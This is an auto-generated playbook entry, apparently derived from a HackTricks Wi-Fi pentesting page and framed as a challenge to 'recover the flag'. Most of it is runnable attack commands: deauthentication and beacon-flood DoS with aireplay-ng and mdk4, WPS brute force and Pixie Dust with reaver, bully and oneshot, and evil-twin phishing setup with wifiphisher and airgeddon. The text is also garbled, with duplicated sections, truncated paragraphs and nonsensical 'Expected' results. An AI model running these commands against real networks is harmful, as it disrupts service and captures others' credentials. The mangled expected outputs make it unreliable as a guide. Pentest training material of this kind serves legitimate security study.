# Pentesting Wifi

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4150D778DB6F930A`
> Repository: shishirsub10/hacktricks
> Original path: generic-methodologies-and-resources/pentesting-wifi/README.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/pentesting-wifi/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

DoS Deauthentication/disassociation -- Disconnect everyone (or a specific ESSID/Client) Random fake APs -- Hide nets, possible crash scanners Overload AP -- Try to kill the AP (usually not very useful) WIDS -- Play with the IDS TKIP, EAPOL -- Some specific attacks to DoS some APs Cracking Crack WEP (several tools and methods) WPA-PSK WPS pin "Brute-Force" WPA PMKID bruteforce \[DoS +] WPA handshake capture + Cracking WPA-MGT Username capture Bruteforce Credentials Evil Twin (with or without DoS) Open Evil Twin \[+ DoS] -- Useful to capture captive portal creds and/or perform LAN attacks WPA-PSK Evil Twin -- Useful to network attacks if you know the password WPA-MGT -- Useful to capture company credentials KARMA, MANA, Loud MANA, Known beacon Open -- Useful to capture captive portal creds and/or perform LAN attacks WPA -- Useful to capture WPA handshakes

## Concept

DoS Deauthentication/disassociation -- Disconnect everyone (or a specific ESSID/Client) Random fake APs -- Hide nets, possible crash scanners Overload AP -- Try to kill the AP (usually not very useful) WIDS -- Play with the IDS TKIP, EAPOL -- Some specific attacks to DoS some APs Cracking Crack WEP (several tools and methods) WPA-PSK WPS pin "Brute-Force" WPA PMKID bruteforce \[DoS +] WPA handshake capture + Cracking WPA-MGT Username capture Bruteforce Credentials Evil Twin (with or without DoS) Open Evil Twin \[+ DoS] -- Useful to capture captive portal creds and/or perform LAN attacks WPA-PSK Evil Twin -- Useful to network attacks if you know the password WPA-MGT -- Useful to capture company credentials KARMA, MANA, Loud MANA, Known beacon Open -- Useful to capture captive portal creds and/or perform LAN attacks WPA -- Useful to capture WPA handshakes

## Objective

Reproduce the documented solution for Pentesting Wifi and recover the flag.

## Prerequisites

- Install: apt install isc-dhcp-server; apt-get install sslstrip asleap bettercap mdk4 hostapd beef-xss lighttpd dsniff hostapd-wpe; apt-get install pyrit #Not working for newer versions of kali

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Airgeddon
- Airgeddon (command 2)
- wifiphisher
- Deauthentication Packets

## Tools

python, file, wireshark, tshark, tcpdump, hashcat, john, git, docker

## Phases

### analysis: Airgeddon

Run airgeddon with docker From: https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/Docker%20Linux

```bash
mv `which dhcpd` `which dhcpd`.old
apt install isc-dhcp-server
apt-get install sslstrip asleap bettercap mdk4 hostapd beef-xss lighttpd dsniff hostapd-wpe
```

### analysis: Airgeddon (command 2)

Run airgeddon with docker From: https://github.com/v1s1t0r1sh3r3/airgeddon/wiki/Docker%20Linux

```bash
docker run \
          --rm \
          -ti \
          --name airgeddon \
          --net=host \
          --privileged \
          -p 3000:3000 \
          -v /tmp:/io \
          -e DISPLAY=$(env | grep DISPLAY | awk -F "=" '{print $2}') \
          v1s1t0r1sh3r3/airgeddon
```

### analysis: wifiphisher

It can perform Evil Twin, KARMA, and Known Beacons attacks and then use a phishing template to manage to obtain the network real password or capture social network credentials.

```bash
git clone https://github.com/wifiphisher/wifiphisher.git # Download the latest revision
cd wifiphisher # Switch to tool's directory
sudo python setup.py install # Install any dependencies
```

### analysis: Deauthentication Packets

Description from here:. Deauthentication attacks, a prevalent method in Wi-Fi hacking, involve forging "management" frames to forcefully disconnect devices from a network. These unencrypted packets deceive clients into believing they are from the legitimate network, enabling attackers to collect WPA handshakes for cracking purposes or to persistently disrupt network connections. This tactic, alarming in its simplicity, is widely used and has significant implications for network security. Deauthe

**Expected:** aireplay-ng -0 0 -a 00:14:6C:7E:40:80 -c 00:0F:B5:34:30:30 ath0

### analysis: Disassociation Packets

Disassociation packets, similar to deauthentication packets, are a type of management frame used in Wi-Fi networks. These packets serve to sever the connection between a device (such as a laptop or smartphone) and an access point (AP). The primary distinction between disassociation and deauthentication lies in their usage scenarios. While an AP emits deauthentication packets to remove rogue devices explicitly from the network, disassociation packets are typically sent when the AP is undergoing a

```bash
# -c 
# -b victim_client_mac.txt contains the MAC address of the device to eliminate
# -e WifiName is the name of the wifi
# -B BSSID is the BSSID of the AP
# Notice that these and other parameters aare optional, you could give onli the ESSID and md4k will automatically search for it, wait for finding clients and deauthenticate them
mdk4 wlan0mon d -c 5 -b victim_client_mac.txt -E WifiName -B EF:60:69:D7:69:2F
```

### exploitation: **More DOS attacks by mdk4**

In here. ATTACK MODE b: Beacon Flooding Sends beacon frames to show fake APs at clients. This can sometimes crash network scanners and even drivers! ATTACK MODE a: Authentication Denial-Of-Service Sending authentication frames to all accessible Access Points (APs) within range can overload these APs, especially when numerous clients are involved. This intense traffic can lead to system instability, causing some APs to freeze or even reset. ATTACK MODE p: SSID Probing and Bruteforcing Probing Acc

```bash
# -a Use also non-printable caracters in generated SSIDs and create SSIDs that break the 32-byte limit
# -w n (create Open) t (Create WPA/TKIP) a (Create WPA2/AES)
# -m use real BSSIDS
# All the parameters are optional and you could load ESSIDs from a file
mdk4 wlan0mon b -a -w nta -m
```

**Expected:** show fake APs at clients.

### exploitation: **More DOS attacks by mdk4** (command 2)

In here. ATTACK MODE b: Beacon Flooding Sends beacon frames to show fake APs at clients. This can sometimes crash network scanners and even drivers! ATTACK MODE a: Authentication Denial-Of-Service Sending authentication frames to all accessible Access Points (APs) within range can overload these APs, especially when numerous clients are involved. This intense traffic can lead to system instability, causing some APs to freeze or even reset. ATTACK MODE p: SSID Probing and Bruteforcing Probing Acc

```bash
# -a BSSID send random data from random clients to try the DoS
# -i BSSID capture and repeat pakets from authenticated clients
# -m use real MACs
# only -a or -i can be used
mdk4 wlan0mon a [-i EF:60:69:D7:69:2F] [-a EF:60:69:D7:69:2F] -m
```

**Expected:** show fake APs at clients.

### exploitation: **More DOS attacks by mdk4** (command 3)

In here. ATTACK MODE b: Beacon Flooding Sends beacon frames to show fake APs at clients. This can sometimes crash network scanners and even drivers! ATTACK MODE a: Authentication Denial-Of-Service Sending authentication frames to all accessible Access Points (APs) within range can overload these APs, especially when numerous clients are involved. This intense traffic can lead to system instability, causing some APs to freeze or even reset. ATTACK MODE p: SSID Probing and Bruteforcing Probing Acc

```bash
# -t  of a TKIP AP
# -j use inteligent replay to create the DoS
mdk4 wlan0mon m -t EF:60:69:D7:69:2F [-j]
```

**Expected:** show fake APs at clients.

### exploitation: WPS Bruteforce

There are 2 main tools to perform this action: Reaver and Bully. Reaver has been designed to be a robust and practical attack against WPS, and has been tested against a wide variety of access points and WPS implementations. Bully is a new implementation of the WPS brute force attack, written in C. It has several advantages over the original reaver code: fewer dependencies, improved memory and cpu performance, correct handling of endianness, and a more robust set of options. The attack exploits t

```bash
reaver -i wlan1mon -b 00:C0:CA:78:B1:37 -c 9 -b -f -N [-L -d 2] -vvroot
bully wlan1mon -b 00:C0:CA:78:B1:37 -c 9 -S -F -B -v 3
```

### exploitation: WPS Pixie Dust attack

Dominique Bongard discovered a flaw in some Access Points (APs) concerning the creation of secret codes, known as nonces (E-S1 and E-S2). If these nonces can be figured out, cracking the AP's WPS PIN becomes easy. The AP reveals the PIN within a special code (hash) to prove it's legitimate and not a fake (rogue) AP. These nonces are essentially the "keys" to unlocking the "safe" that holds the WPS PIN. More on this can be found here). In simple terms, the issue is that some APs did not use rando

```bash
reaver -i wlan1mon -b 00:C0:CA:78:B1:37 -c 9 -K 1 -N -vv
bully  wlan1mon -b 00:C0:CA:78:B1:37 -d -v 3
```

**Expected:** reveals the PIN within a special code (hash) to prove it's legitimate and not a fake (rogue) AP.

### exploitation: WPS Pixie Dust attack (command 2)

Dominique Bongard discovered a flaw in some Access Points (APs) concerning the creation of secret codes, known as nonces (E-S1 and E-S2). If these nonces can be figured out, cracking the AP's WPS PIN becomes easy. The AP reveals the PIN within a special code (hash) to prove it's legitimate and not a fake (rogue) AP. These nonces are essentially the "keys" to unlocking the "safe" that holds the WPS PIN. More on this can be found here). In simple terms, the issue is that some APs did not use rando

```bash
./oneshot -i wlan0 -K -b 00:C0:CA:78:B1:37
```

**Expected:** reveals the PIN within a special code (hash) to prove it's legitimate and not a fake (rogue) AP.

### exploitation: Null Pin attack

Some poorly designed systems even let a Null PIN (an empty or nonexistent PIN) grant access, which is quite unusual. The tool Reaver is capable of testing for this vulnerability, unlike Bully.

```bash
reaver -i wlan1mon -b 00:C0:CA:78:B1:37 -c 9 -f -N -g 1 -vv -p ''
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `generic-methodologies-and-resources/pentesting-wifi/README.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/generic-methodologies-and-resources/pentesting-wifi/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
